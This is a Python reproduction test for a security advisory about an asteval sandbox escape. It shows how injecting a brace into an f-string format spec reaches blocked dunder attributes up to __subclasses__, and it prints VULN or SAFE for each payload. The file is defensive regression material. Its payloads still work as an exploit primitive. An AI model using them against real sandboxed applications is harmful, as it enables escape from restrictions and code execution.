"""
Reproduction for GHSA-vp47-9734-prjw: f-string format spec injection
bypasses asteval sandbox dunder attribute restrictions.

Advisory:  https://github.com/advisories/GHSA-vp47-9734-prjw
Location:  asteval/asteval.py  on_formattedvalue()
Root cause: on_formattedvalue() builds a format template
    fmt = f'{{__fstring__:{self.run(node.format_spec)}}}'
  and then calls  fmt.format(__fstring__=val)  using Python's native
  str.format(), which dispatches attribute lookups through the standard
  Formatter.get_field() → getattr() path, completely bypassing asteval's
  safe_getattr / on_attribute dunder checks.

  By injecting a closing brace in the user-controlled format_spec,
  an attacker can break out of the intended format-spec position and
  introduce a NEW replacement field with arbitrary attribute traversal
  (e.g. __class__, __mro__, __subclasses__), none of which are filtered
  by the sandbox.

How to run:
    pip install -e .
    python test_ghsa_vp47_9734_prjw.py

Expected output when vulnerable:
    All three "VULN" lines print, showing dunder access succeeded.
Expected output when fixed (safe_format is used):
    All three tests print "SAFE", meaning AttributeError was raised.
"""

from asteval import Interpreter


def test_fstring_format_spec_dunder_bypass():
    """
    Demonstrate that f-string format spec injection lets an attacker
    access __class__ (and deeper dunders) that on_attribute blocks.
    """

    # ── 1. Confirm the sandbox blocks direct dunder access ──────────
    interp = Interpreter()
    interp("x = dict.__class__", raise_errors=False)
    assert interp.error, "direct __class__ access should be blocked"
    err_type, _ = interp.error[0].get_error()
    assert err_type == "AttributeError"
    print("[PASS] Direct dict.__class__ is blocked by on_attribute")

    # ── 2. Bypass via f-string format spec injection: __class__ ─────
    interp = Interpreter()
    # The spec string injects: '} {__fstring__.__class__'
    # on_formattedvalue builds the template:
    #   {__fstring__:} {__fstring__.__class__}
    # Python's native str.format() resolves __class__ via getattr(),
    # completely skipping safe_getattr.
    interp("""
spec = '} {__fstring__.__class__'
result = f"{dict:{spec}}"
""", raise_errors=False)

    if interp.error:
        print("[SAFE] __class__ bypass was blocked (vulnerability is fixed)")
    else:
        result = interp.symtable.get("result")
        assert "<class 'type'>" in str(result), f"unexpected: {result}"
        print(f"[VULN] __class__ accessed via f-string bypass: {result}")

    # ── 3. Chain deeper: __class__.__mro__ ──────────────────────────
    interp = Interpreter()
    interp("""
spec = '} {__fstring__.__class__.__mro__'
result = f"{dict:{spec}}"
""", raise_errors=False)

    if interp.error:
        print("[SAFE] __mro__ bypass was blocked (vulnerability is fixed)")
    else:
        result = interp.symtable.get("result")
        assert "object" in str(result), f"unexpected: {result}"
        print(f"[VULN] __mro__ accessed via f-string bypass: {result}")

    # ── 4. Chain deeper: __subclasses__ ─────────────────────────────
    interp = Interpreter()
    interp("""
spec = '} {__fstring__.__class__.__mro__[1].__subclasses__'
result = f"{dict:{spec}}"
""", raise_errors=False)

    if interp.error:
        print("[SAFE] __subclasses__ bypass was blocked (vulnerability is fixed)")
    else:
        result = interp.symtable.get("result")
        assert "__subclasses__" in str(result), f"unexpected: {result}"
        print(f"[VULN] __subclasses__ accessed via f-string bypass: {result}")


if __name__ == "__main__":
    test_fstring_format_spec_dunder_bypass()
